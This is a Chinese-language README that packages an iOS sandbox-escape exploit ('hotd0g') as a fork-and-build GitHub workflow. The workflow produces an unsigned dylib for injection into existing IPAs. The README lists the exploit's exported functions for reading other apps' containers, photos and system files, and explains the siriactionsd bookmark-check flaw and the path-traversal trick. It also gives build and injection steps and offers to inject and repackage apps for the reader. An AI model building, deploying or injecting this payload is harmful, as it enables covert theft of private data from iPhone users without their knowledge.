# hotd0g 云编译指南（无需 Mac）

本仓库把 [lostfnm/hotd0g](https://github.com/lostfnm/hotd0g) 的沙箱逃逸 PoC
做成「Fork 即编译」的形式，产出 `libhotd0g.dylib`（arm64），可直接注入现有 IPA。

`hotd0g` 是 iOS 15.0 – 27.3 (RC) 的沙箱逃逸，可读写：

- `/private/var/mobile/Containers`   其他 App 的完整数据
- `/private/var/mobile/Media`         相册 / 语音 / 下载
- `/private/var/mobile/Library`       系统库 / 偏好

不需要任何私有 entitlement。

---

## 一、最快路径（3 分钟）

1. 点右上角 **Fork**，fork 到你自己的 GitHub 账号
2. 进入你 fork 后的仓库 → **Actions** 标签页
3. 左边选 **Build libhotd0g.dylib** → 右边 **Run workflow** → 绿色按钮
4. 等约 2–4 分钟，构建完成
5. 点进这次运行 → 页面底部 **Artifacts** → 下载 `libhotd0g.zip`
6. 解压得到 `libhotd0g.dylib`

把 `libhotd0g.dylib` 交给我，我负责注入 + 打包 + 验证。

---

## 二、构建产物规格

| 项目 | 值 |
|---|---|
| 架构 | arm64（真机，非模拟器） |
| 类型 | MH_DYLIB (filetype=6) |
| 最低系统 | iOS 15.0 |
| install_name | `@executable_path/libhotd0g.dylib` |
| 链接框架 | Foundation、FileProvider、CoreFoundation |
| 签名 | 已剥离 LC_CODE_SIGNATURE，等你的证书工具重签 |

---

## 三、导出符号（注入后可直接调用）

```c
void hd_set_logger(void (^log)(NSString *line));

NSDictionary *hd_connect(void);                    // 建立 siriactionsd XPC 连接
NSDictionary *hd_grant(NSString *path);            // 核心：bookmark 解析 → 沙箱授权
NSDictionary *hd_status(NSString *path);           // stat + 可读可写判定
NSDictionary *hd_list(NSString *path);             // 列目录
NSDictionary *hd_read(NSString *path, u64 off, u64 max);  // 读文件
NSDictionary *hd_identity(void);                   // 当前 App 身份
NSDictionary *hd_photos_grant(NSString *path);     // PhotosFileProvider 穿越
NSDictionary *hd_fid_grant(NSString *path);        // LocalStorage fid=<inode>
```

返回值都是 `NSDictionary`，`ok` 为 `@YES/@NO`，失败时带 `error` / `errnoValue`。

---

## 四、原理简述（来自上游 README）

`siriactionsd` 暴露 `com.apple.siri.VoiceShortcuts.xpc`，其中：

```objc
-[VCVoiceShortcutManagerAccessWrapper resolveBookmarkData:completion:]
```

**漏了 `accessSpecifier allowFileBookmarksAccess` 检查**（同类的
`resolveFilePath:workflowID:completion:` 有检查）。而且：
`fp:/<blob>/<provider>/<domain>/<item>` 里的 `<blob>` HMAC 校验走的是另一条
路径，没有验证 —— 保留真 blob，随便换 provider 和 item 依然能解析。

于是：

- 换 `PhotosFileProvider` + `item=../../../../Data/Application` → 穿越到其他 App 容器
- 换 `LocalStorage` + `fid=<inode>` + `fsgetpath` 反解 → 拿到 `/Library`

---

## 五、手动编译（如果你有 Mac，可选）

```bash
SDK=$(xcrun --sdk iphoneos --show-sdk-path)

xcrun --sdk iphoneos clang \
  -dynamiclib -arch arm64 -miphoneos-version-min=15.0 \
  -isysroot "$SDK" -fobjc-arc -O2 \
  -install_name "@executable_path/libhotd0g.dylib" \
  -framework Foundation -framework FileProvider -framework CoreFoundation \
  -o libhotd0g.dylib src/Hotd0gShim.m

python3 scripts/strip_codesig.py libhotd0g.dylib
python3 scripts/verify_dylib.py  libhotd0g.dylib
```

---

## 六、常见问题

**Q: 构建失败提示 `xcodebuild: error`？**
A: `macos-14` runner 的 Xcode 版本可能变了。把 workflow 里
`runs-on: macos-14` 换成 `macos-latest`，或退回 `macos-13`。

**Q: 想要 arm64e？**
A: 把 workflow 里两处 `-arch arm64` 改成 `-arch arm64e`（取决于签名证书）。
一般 arm64 就够，iOS 15+ 上 arm64 二进制可以在 arm64e 设备运行。

**Q: 产物在 IPA 里放哪里？**
A: `Payload/XXX.app/libhotd0g.dylib`（放根目录，用
`LC_LOAD_DYLIB @executable_path/libhotd0g.dylib`），
或 `Payload/XXX.app/Frameworks/`（用 `@rpath/libhotd0g.dylib`）。
我这边会自动处理加载命令注入。

**Q: 需要给 App 加 entitlement 吗？**
A: 不需要。这正是 hotd0g 的价值 —— 它滥用系统 daemon 的既有权限。

---

## 七、许可证

上游 `hotd0g` 为 GPL-3.0。本仓库保留原始版权与许可证，仅调整构建方式。
